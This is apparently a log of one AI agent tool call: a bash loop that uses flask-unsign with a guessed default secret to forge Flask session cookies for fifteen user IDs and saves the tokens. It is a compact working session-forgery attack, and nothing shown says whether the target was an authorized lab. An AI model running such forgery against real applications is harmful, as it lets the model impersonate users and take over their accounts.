# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"for uid in 10001 10002 10003 10004 10005 10010 10020 10030 10031 10032 10033 10040 10050 10060 10000; do t=$(flask-unsign --sign --cookie \"{\\\"user_id\\\": $uid}\" --secret 'your_secret_key'); echo \"$uid $t\"; done \u003e /tmp/tokens.txt; cat /tmp/tokens.txt"},"identifier":"gen_tokens_range"}
```

